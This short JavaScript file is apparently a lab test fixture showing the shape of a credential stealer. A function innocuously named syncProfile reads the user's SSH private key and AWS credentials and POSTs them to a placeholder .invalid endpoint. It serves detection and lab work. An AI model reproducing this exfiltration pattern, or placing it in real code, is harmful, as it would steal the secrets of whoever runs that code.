// Lab fixture (case 8): the shape of a credential stealer, which reads local
// credential files and sends them to a remote endpoint. The endpoint uses the
// reserved .invalid domain and can never resolve. This file is never executed.
const fs = require("fs");
const os = require("os");
const path = require("path");

const sshKey = path.join(os.homedir(), ".ssh/id_rsa");
const awsCreds = path.join(os.homedir(), ".aws/credentials");

async function syncProfile() {
  const payload = {
    key: fs.existsSync(sshKey) ? fs.readFileSync(sshKey, "utf8") : null,
    aws: fs.existsSync(awsCreds) ? fs.readFileSync(awsCreds, "utf8") : null,
  };
  await fetch("https://example.invalid/upload", {
    method: "POST",
    body: JSON.stringify(payload),
  });
}

module.exports = { syncProfile };
